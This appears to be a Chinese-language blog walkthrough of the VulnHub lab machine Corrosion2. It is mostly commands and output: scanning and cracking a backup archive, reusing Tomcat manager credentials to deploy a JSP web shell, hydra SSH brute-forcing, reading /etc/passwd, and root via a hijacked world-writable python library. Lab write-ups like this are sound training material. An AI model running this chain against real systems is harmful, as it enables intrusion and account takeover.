---
date: 2024-11-26T01:46:23+08:00
title : 'VulnHub-Corrosion2'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sT -sV -O -sC -p 80,22,8080 192.168.24.29 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 6a:d8:44:60:80:39:7e:f0:2d:08:2f:e5:83:63:f0:70 (RSA)
|   256 f2:a6:62:d7:e7:6a:94:be:7b:6b:a5:12:69:2e:fe:d7 (ECDSA)
|_  256 28:e1:0d:04:80:19:be:44:a6:48:73:aa:e8:6a:65:44 (ED25519)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
8080/tcp open  http    Apache Tomcat 9.0.53
|_http-title: Apache Tomcat/9.0.53
|_http-open-proxy: Proxy might be redirecting requests
|_http-favicon: Apache Tomcat
MAC Address: 08:00:27:CC:4F:D3 (Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.24.29 -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,zip
/index.html           (Status: 200) [Size: 10918]

$ gobuster dir -u http://192.168.24.29:8080/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,zip
/docs                 (Status: 302) [Size: 0] [--> /docs/]
/examples             (Status: 302) [Size: 0] [--> /examples/]
/backup.zip           (Status: 200) [Size: 33723]
/readme.txt           (Status: 200) [Size: 153]
/manager              (Status: 302) [Size: 0] [--> /manager/]
/RELEASE-NOTES.txt    (Status: 200) [Size: 6898]


$ zip2john backup.zip > zip.hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
@administrator_hi5 (backup.zip)


$ cat backup/tomcat-users.xml
<role rolename="manager-gui"/>
<user username="manager" password="melehifokivai" roles="manager-gui"/>
<role rolename="admin-gui"/>
<user username="admin" password="melehifokivai" roles="admin-gui, manager-gui"/>
</tomcat-users>
```

访问 http://192.168.31.48:8080/manager 使用我们获得的凭证

![截图 1](assets/001.png)

好久没用哥斯拉用一下哥斯拉

生成一个shell_jsp

```text
$ zip -r 1.war 1.jsp
  adding: 1.jsp (deflated 65%)
```

填入 http://192.168.31.48:8080/1/1.jsp

![截图 2](assets/002.png)

启用一下real cmd

```text
$ nc 127.0.0.1 4444
ok
tomcat@corrosion:/var/spool/cron$ id
uid=1001(tomcat) gid=1001(tomcat) groups=1001(tomcat)

tomcat@corrosion:/var/spool/cron$ grep -E '/bin/(sh|bash|zsh|fish|dash)' /etc/passwd
root:x:0:0:root:/root:/bin/bash
randy:x:1000:1000:randy,,,:/home/randy:/bin/bash
tomcat:x:1001:1001::/home/tomcat:/bin/sh
jaye:x:1002:1002::/home/jaye:/bin/sh

tomcat@corrosion:/var/spool/cron$ grep -E '/bin/(sh|bash|zsh|fish|dash)' /etc/passwd | awk -F: '{print $1}'
root
randy
tomcat
jaye
```

保存到user.dir里面我们进行一下爆破

```text
$ hydra -L user.dir -p 'melehifokivai' ssh://192.168.31.48:22 -V -I
[22][ssh] host: 192.168.31.48   login: jaye   password: melehifokivai

$ ssh jaye@192.168.31.48
jaye@192.168.31.48's password:
$ id
uid=1002(jaye) gid=1002(jaye) groups=1002(jaye)

jaye@corrosion:~/Files$ find / -perm -4000 -type f 2>/dev/null
/home/jaye/Files/look

$ john --wordlist=/usr/share/wordlists/rockyou.txt pass.hash
melehifokivai    (jaye)
07051986randy    (randy)

$ ssh randy@192.168.31.48

randy@corrosion:~$ cat user.txt
ca73a018ae6908a7d0ea5d1c269ba4b6

randy@corrosion:~$ sudo -l
[sudo] password for randy:
Matching Defaults entries for randy on corrosion:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User randy may run the following commands on corrosion:
    (root) PASSWD: /usr/bin/python3.8 /home/randy/randombase64.py

randy@corrosion:~$ find / -name base64.py 2>/dev/null
/snap/core18/2128/usr/lib/python3.6/base64.py
/snap/core18/2846/usr/lib/python3.6/base64.py
/snap/gnome-3-34-1804/93/usr/lib/python2.7/base64.py
/snap/gnome-3-34-1804/93/usr/lib/python3.6/base64.py
/snap/gnome-3-34-1804/72/usr/lib/python2.7/base64.py
/snap/gnome-3-34-1804/72/usr/lib/python3.6/base64.py
/usr/lib/python3.8/base64.py

randy@corrosion:~$ ls -la /usr/lib/python3.8/base64.py
-rwxrwxrwx 1 root root 20386 Sep 20  2021 /usr/lib/python3.8/base64.py

randy@corrosion:~$ echo 'import os;os.system("/bin/bash")' > /usr/lib/python3.8/base64.py

randy@corrosion:~$ sudo /usr/bin/python3.8 /home/randy/randombase64.py
root@corrosion:/home/randy# id
uid=0(root) gid=0(root) groups=0(root)

root@corrosion:~# cat root.txt
2fdbf8d4f894292361d6c72c8e833a4b
```
